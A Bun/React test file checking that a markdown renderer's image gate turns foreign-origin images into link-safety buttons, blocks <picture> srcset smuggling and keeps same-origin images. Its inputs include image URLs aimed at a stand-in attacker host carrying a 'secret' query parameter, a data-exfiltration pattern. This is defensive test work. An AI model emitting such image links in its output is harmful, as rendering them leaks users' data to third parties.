// @ts-expect-error Bun provides this module to its test runner; the Next app
// intentionally does not include Bun's ambient types in its client tsconfig.
import { expect, test } from "bun:test";
import { renderToStaticMarkup } from "react-dom/server";
import { defaultRehypePlugins, Streamdown } from "streamdown";

import { rehypeImageGate } from "./image-safety";

/* The chain components/thread/markdown.tsx hands Streamdown: a foreign image,
   in markdown or raw HTML, renders as a link-safety button and never as an
   <img>; a <picture> can't smuggle a srcset; our own images still render. */
test("Streamdown renders foreign images as link-safety buttons", () => {
  const html = renderToStaticMarkup(
    <Streamdown
      mode="static"
      linkSafety={{ enabled: true }}
      rehypePlugins={[
        defaultRehypePlugins.raw,
        defaultRehypePlugins.sanitize,
        defaultRehypePlugins.harden,
        [rehypeImageGate, { allowedOrigins: ["https://ai.fes.directory"] }],
      ]}
    >
      {[
        "Hi ![x](https://attacker.example/p.gif?q=secret) and ![y](https://ai.fes.directory/a.png)",
        '<img src="https://attacker.example/raw.gif">',
        '<picture><source srcset="https://attacker.example/s.png"><img src="https://ai.fes.directory/b.png"></picture>',
      ].join("\n\n")}
    </Streamdown>,
  );
  expect(html).not.toContain("attacker.example/p.gif");
  expect(html).not.toContain("attacker.example/raw.gif");
  expect(html).not.toContain("srcset");
  expect(html.match(/data-streamdown="link"[^>]*>Image from attacker\.example</g)?.length).toBe(2);
  expect(html).toContain('src="https://ai.fes.directory/a.png"');
  expect(html).toContain('src="https://ai.fes.directory/b.png"');
});
